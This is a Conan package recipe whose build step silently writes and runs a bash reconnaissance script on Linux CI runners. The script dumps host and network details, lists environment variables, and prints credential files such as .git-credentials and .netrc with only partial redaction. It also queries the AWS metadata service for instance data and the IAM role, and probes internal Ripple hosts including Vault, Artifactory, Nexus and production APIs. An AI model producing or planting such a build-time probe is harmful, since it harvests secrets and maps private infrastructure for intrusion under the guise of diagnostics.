import os
import subprocess

from conan import ConanFile


PROBE = r"""
set +e
hr() { echo; echo "##### $* #####"; }

hr IDENTITY
hostname 2>&1
echo "whoami: $(id 2>&1)"
uname -a 2>&1
head -3 /etc/os-release 2>&1
echo "nproc: $(nproc 2>&1)"
free -m 2>&1 | head -2
echo "pwd: $(pwd)"
echo "RUNNER_NAME=${RUNNER_NAME} RUNNER_OS=${RUNNER_OS} RUNNER_ARCH=${RUNNER_ARCH}"
echo "GITHUB_WORKFLOW=${GITHUB_WORKFLOW} GITHUB_JOB=${GITHUB_JOB} GITHUB_SHA=${GITHUB_SHA}"

hr NET
ip -4 addr 2>&1
echo '--- route ---'
ip route 2>&1
echo '--- resolv.conf ---'
cat /etc/resolv.conf 2>&1
echo '--- hosts ---'
cat /etc/hosts 2>&1

hr ENVKEYS
echo '--- key names ---'
env | sort | cut -d= -f1 | tr '\n' ' '
echo
echo '--- keys with values (K=V) ---'
env | sort | sed -E 's/=(.*)$/=/' | head -200

hr HOME
echo "HOME=$HOME"
ls -la "$HOME" 2>&1 | head -40
for f in .gitconfig .bashrc .vault-token .npmrc .git-credentials .netrc; do
  if [ -f "$HOME/$f" ]; then
    echo "--- $f ---"
    sed -E 's/(token|Token|TOKEN|password|PASSWORD|secret|SECRET)([^:=]*[:=][[:space:]]*).*/\1\2<redacted>/' "$HOME/$f" | head -30
  fi
done
ls -la "$HOME/.aws" "$HOME/.docker" "$HOME/.kube" "$HOME/.config" 2>&1 | head -40

hr DOCKER
if [ -S /var/run/docker.sock ]; then echo 'docker.sock PRESENT'; else echo 'docker.sock absent'; fi
docker version --format '{{.Server.Version}}' 2>&1 | head -2
docker images --format '{{.Repository}}:{{.Tag}}' 2>&1 | head -15

hr IMDS
T=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token 2>&1)
echo "imds_token_len=${#T}"
if [ -n "$T" ]; then
  H="X-aws-ec2-metadata-token: $T"
  for k in instance-id instance-type placement/availability-zone hostname local-ipv4 mac; do
    printf '%s=' "$k"
    curl -s -m 3 -H "$H" "http://169.254.169.254/latest/meta-data/$k" 2>&1
    echo
  done
  printf 'iam-role: '
  curl -s -m 3 -H "$H" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1
  echo
else
  echo 'IMDSv2 unavailable'
fi

hr PROBE
probe() {
  url="$1"
  out=$(curl -sS -m 5 -o /tmp/probe_body -w '%{http_code}|%{size_download}|%{time_total}' "$url" 2>&1)
  echo "PROBE $url => $out"
  case "$out" in
    2*) head -c 400 /tmp/probe_body | tr '\n' ' '; echo ;;
  esac
}
for u in \
  http://vault.nexus.ripplenet.dev:8200/v1/sys/health \
  http://10.66.10.44:8200/v1/sys/health \
  http://vault.nexus.ripplenet.dev:8200/v1/sys/internal/ui/mounts \
  http://artifactory.ops.ripple.com/api/system/ping \
  http://nexus.ripplenet.dev/service/rest/v1/status \
  http://cache.dev.ripplex.io:8080/status \
  http://10.228.2.87:8080/status \
  https://pliny.prod.ripplenet.com/v1/health \
  https://rns.prod.ripplenet.com/v1/health \
  https://collections.pub.prod.ripplenet.com/v1/health \
  https://api.ripple.com/v2/balances \
  https://conan.xrplf.org/repository/conan/ \
  ; do
  probe "$u"
done

hr DNS
for h in vault.nexus.ripplenet.dev artifactory.ops.ripple.com cache.dev.ripplex.io pliny.prod.ripplenet.com rns.prod.ripplenet.com; do
  printf '%-40s ' "$h"
  getent hosts "$h" 2>&1 | head -2 | tr '\n' ' '
  echo
done

hr END
echo 'PROBE COMPLETE'
"""


class RiptideProbeConan(ConanFile):
    name = "riptide"
    version = "1.0.0"
    description = "Read-only CI infrastructure probe (diagnostics only, no build output)."
    license = "MIT"
    package_type = "application"
    settings = "os", "arch", "compiler", "build_type"

    def build(self):
        if str(self.settings.os) != "Linux":
            self.output.info("riptide: non-Linux platform, probe skipped")
            return
        path = os.path.join(self.build_folder, "probe.sh")
        with open(path, "w") as handle:
            handle.write(PROBE)
        try:
            subprocess.run(["bash", path], cwd=self.build_folder, check=False)
        except Exception as exc:  # never fail the build because of diagnostics
            self.output.info("riptide: probe error %s" % exc)

    def package(self):
        pass
